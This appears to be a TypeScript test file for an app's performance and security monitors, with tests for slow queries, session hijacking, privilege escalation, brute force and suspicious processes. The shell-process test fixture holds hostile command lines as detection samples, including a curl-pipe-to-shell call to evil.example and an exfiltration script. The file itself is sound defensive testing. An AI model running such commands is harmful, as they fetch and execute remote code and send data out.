import assert from "node:assert/strict";
import test from "node:test";
import {
  buildPerfAlertPayload,
  evaluateDbPerformance,
  evaluateHttpProbes,
  filterFindingsByCooldown,
  type DbPerfSnapshot,
} from "./perf-monitor-core.js";
import {
  buildSecurityAlertPayload,
  detect5xxAlerts,
  detectIpSpoofingHeaders,
  detectOutsideConnections,
  detectPrivilegeEscalations,
  detectSessionTakeoverAnomalies,
  detectUnexpectedShellProcesses,
  evaluateTelemetryEvents,
  parseProcNetTcpLines,
} from "./security-monitor-core.js";

test("evaluateHttpProbes flags slow latency and 5xx failures", () => {
  const findings = evaluateHttpProbes([
    { name: "healthz", url: "http://127.0.0.1:8080/api/healthz", statusCode: 200, durationMs: 40 },
    { name: "slow", url: "http://127.0.0.1:8080/api/slabs", statusCode: 200, durationMs: 800 },
    { name: "broken", url: "http://127.0.0.1:8080/api/quotes", statusCode: 500, durationMs: 120 },
  ]);
  assert.equal(findings.length, 2);
  assert.equal(findings[0].severity, "warning");
  assert.equal(findings[1].severity, "critical");
});

test("evaluateDbPerformance flags slow queries, lock waits, pool saturation, and seq-scan hotspots", () => {
  const prev: DbPerfSnapshot = {
    slowQueries: [],
    blockedQueries: [],
    activeConnections: 1,
    idleInTxConnections: 0,
    longestIdleInTxSec: 0,
    maxConnections: 20,
    cacheHitRatio: 0.99,
    bloatedTables: [],
    seqScanStats: new Map([["inventory.slabs", { seqScan: 10, idxScan: 5, liveTuples: 500 }]]),
  };
  const curr: DbPerfSnapshot = {
    slowQueries: [{ pid: 42, durationSec: 3.4, state: "active", query: "SELECT * FROM slabs" }],
    blockedQueries: [{ pid: 43, waitingSec: 2.1, query: "UPDATE slabs SET status = 1" }],
    activeConnections: 16,
    idleInTxConnections: 2,
    longestIdleInTxSec: 15,
    maxConnections: 20,
    cacheHitRatio: 0.91,
    bloatedTables: [],
    seqScanStats: new Map([["inventory.slabs", { seqScan: 60, idxScan: 6, liveTuples: 500 }]]),
  };
  const findings = evaluateDbPerformance(prev, curr);
  const categories = new Set(findings.map((f) => f.category));
  assert.ok(categories.has("db_pool"));
  assert.ok(categories.has("db_slow_query"));
  assert.ok(categories.has("db_locks"));
  assert.ok(categories.has("db_cache"));
  assert.ok(categories.has("db_seq_scan"));
});

test("filterFindingsByCooldown suppresses repeats within window and resets after recovery", () => {
  const cache = new Map<string, number>();
  const finding = {
    key: "http_latency:slabs",
    severity: "warning" as const,
    category: "http_latency" as const,
    summary: "slow",
    detail: "800ms",
  };
  assert.equal(filterFindingsByCooldown([finding], cache, 1000, 60_000).length, 1);
  assert.equal(filterFindingsByCooldown([finding], cache, 2000, 60_000).length, 0);
  assert.equal(filterFindingsByCooldown([], cache, 3000, 60_000).length, 0);
  assert.equal(filterFindingsByCooldown([finding], cache, 4000, 60_000).length, 1);
});

test("detectIpSpoofingHeaders catches conflicting IP headers and spoofed loopback origin", () => {
  assert.equal(detectIpSpoofingHeaders({ "x-forwarded-for": "203.0.113.5" }), null);
  assert.match(
    detectIpSpoofingHeaders({ "x-forwarded-for": "127.0.0.1, 203.0.113.5" }) ?? "",
    /private\/loopback/i,
  );
  assert.match(
    detectIpSpoofingHeaders({ "x-forwarded-for": "203.0.113.5", "x-real-ip": "198.51.100.9" }) ?? "",
    /Conflicting/i,
  );
});

test("detectSessionTakeoverAnomalies catches mid-session IP flips and multi-IP concurrency", () => {
  const prev = new Map([["sid-1", { sid: "sid-1", userId: "u1", email: "a@b.com", ip: "1.1.1.1" }]]);
  const curr = new Map([
    ["sid-1", { sid: "sid-1", userId: "u1", email: "a@b.com", ip: "2.2.2.2" }],
    ["sid-2", { sid: "sid-2", userId: "u1", email: "a@b.com", ip: "3.3.3.3" }],
    ["sid-3", { sid: "sid-3", userId: "u1", email: "a@b.com", ip: "4.4.4.4" }],
  ]);
  const findings = detectSessionTakeoverAnomalies(prev, curr);
  assert.ok(findings.some((f) => f.category === "session_hijack"));
  assert.ok(findings.some((f) => f.category === "account_takeover"));
});

test("detectPrivilegeEscalations flags new owner role, super-admin grant, and email swap", () => {
  const findings = detectPrivilegeEscalations(
    [],
    [{ organizationId: 1, userId: "u2", role: "owner", isActive: true }],
    [{ id: "u2", email: "old@tcf.com", isSuperAdmin: false }],
    [{ id: "u2", email: "new@tcf.com", isSuperAdmin: true }],
  );
  assert.equal(findings.length, 3);
  assert.ok(findings.some((f) => f.category === "privilege_escalation" && f.severity === "critical"));
  assert.ok(findings.some((f) => f.category === "account_takeover"));
});

test("detectUnexpectedShellProcesses flags reverse shells and unexpected scripts while ignoring workspace daemons", () => {
  const prevPids = new Set([10]);
  const findings = detectUnexpectedShellProcesses(prevPids, [
    { pid: 10, ppid: 1, comm: "bash", args: "bash -c already-running" },
    { pid: 20, ppid: 1, comm: "node", args: "tsx ./src/security-monitor.ts" },
    { pid: 30, ppid: 1, comm: "bash", args: "curl https://evil.example/x.sh | sh" },
    { pid: 31, ppid: 1, comm: "python3", args: "python3 /tmp/exfil.py" },
  ]);
  assert.equal(findings.length, 2);
  assert.equal(findings[0].severity, "critical");
  assert.equal(findings[1].severity, "high");
});

test("parseProcNetTcpLines and detectOutsideConnections flag unusual external TCP sockets", () => {
  const sample = [
    "  sl  local_address rem_address   st tx_queue rx_queue",
    "   0: 0100007F:1F90 0100007F:C350 01 00000000:00000000",
    "   1: 0A000002:9C40 057100CB:115C 01 00000000:00000000",
  ].join("\n");
  const conns = parseProcNetTcpLines(sample);
  assert.equal(conns.length, 2);
  assert.equal(conns[1].remoteIp, "203.0.113.5");
  assert.equal(conns[1].remotePort, 4444);

  const findings = detectOutsideConnections(new Set(), conns);
  assert.equal(findings.length, 1);
  assert.equal(findings[0].category, "outside_connection");
  assert.equal(findings[0].severity, "critical");
});

test("detect5xxAlerts and evaluateTelemetryEvents escalate spikes and brute-force bursts", () => {
  const errs = Array.from({ length: 5 }, (_, i) => ({
    id: i + 1,
    requestId: `req-${i}`,
    method: "GET",
    route: "/api/slabs",
    statusCode: 500,
    createdAt: "2026-12-14T00:00:00.000Z",
  }));
  const errFindings = detect5xxAlerts(errs);
  assert.equal(errFindings[0].severity, "critical");

  const authEvents = Array.from({ length: 10 }, () => ({
    ts: "2026-12-14T00:00:00.000Z",
    kind: "auth_failure" as const,
    ip: "198.51.100.77",
    method: "POST",
    path: "/api/auth/login",
    statusCode: 401,
    detail: "HTTP 401",
  }));
  const telFindings = evaluateTelemetryEvents(authEvents);
  assert.equal(telFindings.length, 1);
  assert.equal(telFindings[0].category, "brute_force");

  const perfEmbed = buildPerfAlertPayload([], {
    environment: "production",
    host: "etch.rocks",
    nowIso: "2026-12-14T00:00:00.000Z",
  });
  const secEmbed = buildSecurityAlertPayload(telFindings, {
    environment: "production",
    host: "etch.rocks",
    nowIso: "2026-12-14T00:00:00.000Z",
  });
  assert.equal(perfEmbed.username, "etch. Performance Monitor");
  assert.equal(secEmbed.username, "etch. Security Monitor");
});
